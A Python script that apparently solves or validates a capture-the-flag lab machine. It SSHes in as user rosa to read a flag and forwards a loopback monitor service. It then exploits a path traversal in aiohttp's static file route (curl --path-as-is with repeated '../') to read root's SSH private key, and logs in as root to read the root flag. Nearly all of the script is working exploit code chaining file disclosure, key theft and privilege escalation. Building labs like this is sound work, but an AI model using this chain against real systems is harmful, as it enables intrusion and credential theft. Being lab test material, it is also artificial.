from __future__ import annotations

import os
import pathlib
import subprocess
import time

import requests

TARGET_HOST = os.environ.get("TARGET_HOST", "chemistry-target")
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
ROSA_PASSWORD = os.environ["ROSA_PASSWORD"]
LOCAL_PORT = "18888"


def run(command, timeout=20):
    return subprocess.run(command, check=True, capture_output=True, text=True, timeout=timeout)


def ssh_base():
    return [
        "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "ConnectTimeout=5",
    ]


def main():
    user = run(
        ["sshpass", "-p", ROSA_PASSWORD] + ssh_base()
        + ["-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no",
           f"rosa@{TARGET_HOST}", "cat /home/rosa/user.txt"]
    )
    assert user.stdout.strip() == EXPECTED_USER, "rosa SSH did not return the exact User Flag"

    tunnel = subprocess.Popen(
        ["sshpass", "-p", ROSA_PASSWORD] + ssh_base()
        + ["-N", "-L", f"127.0.0.1:{LOCAL_PORT}:127.0.0.1:8080", f"rosa@{TARGET_HOST}"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        monitor_url = f"http://127.0.0.1:{LOCAL_PORT}/"
        monitor = None
        for _ in range(30):
            try:
                monitor = requests.get(monitor_url, timeout=2)
                if monitor.status_code == 200 and "System Status" in monitor.text:
                    break
            except requests.RequestException:
                pass
            time.sleep(0.5)
        assert monitor is not None and monitor.status_code == 200, "SSH local forward did not reach the loopback monitor"
        for marker in ("System Status", "List Services", "Start Service", "Stop Service", "Check Attacks", "/assets/monitor.css", "/assets/monitor.js"):
            assert marker in monitor.text, "Monitor page is missing visible UI element: " + marker
        assert 'onclick="loadServices()"' in monitor.text, "List Services button is not wired to its action"
        assert "onclick=\"alert('Service control is not available.')\"" in monitor.text, "Start/Stop controls must show a normal unavailable message"
        assert "onclick=\"alert('Attack checks are not available.')\"" in monitor.text, "Check Attacks must show a normal unavailable message"

        monitor_base = monitor_url.rstrip("/")
        css = requests.get(monitor_base + "/assets/monitor.css", timeout=8)
        js = requests.get(monitor_base + "/assets/monitor.js", timeout=8)
        assert css.status_code == 200 and "@media(max-width:700px)" in css.text, "Monitor CSS/mobile layout failed"
        assert js.status_code == 200 and 'fetch("/list_services")' in js.text, "Monitor JavaScript asset failed"
        services = requests.get(monitor_base + "/list_services", timeout=10)
        assert services.status_code == 200, "List Services action returned HTTP " + str(services.status_code)
        service_data = services.json()
        assert isinstance(service_data.get("services"), list) and service_data["services"], "List Services did not return a populated service list"
        print("PASS: monitor HTML, CSS/JS, unavailable controls and live List Services interaction")

        private_key = None
        for depth in (3, 4, 5):
            traversal = "/assets/" + "../" * depth + "root/.ssh/id_rsa"
            result = subprocess.run(
                ["curl", "--path-as-is", "-fsS", "--max-time", "8", monitor_url.rstrip("/") + traversal],
                capture_output=True,
                text=True,
                timeout=10,
            )
            if result.returncode == 0 and "PRIVATE KEY" in result.stdout:
                private_key = result.stdout
                break
        assert private_key, "aiohttp static traversal did not disclose the root SSH private key"

        key_path = pathlib.Path("/tmp/chemistry-root-stage-key")
        key_path.write_text(private_key, encoding="utf-8")
        key_path.chmod(0o600)
        root = run(
            ssh_base()
            + ["-i", str(key_path), "-o", "IdentitiesOnly=yes",
               f"root@{TARGET_HOST}", "cat /root/root.txt"]
        )
        assert root.stdout.strip() == EXPECTED_ROOT, "Root SSH did not return the exact Root Flag"
    finally:
        tunnel.terminate()
        try:
            tunnel.wait(timeout=5)
        except subprocess.TimeoutExpired:
            tunnel.kill()

    print("PASS: SSH rosa retrieves the exact User Flag")
    print("PASS: rosa SSH local forward reaches the root-owned loopback monitor")
    print("PASS: aiohttp 3.9.1 static traversal discloses the actual root SSH key")
    print("PASS: root SSH retrieves the exact Root Flag")


if __name__ == "__main__":
    main()
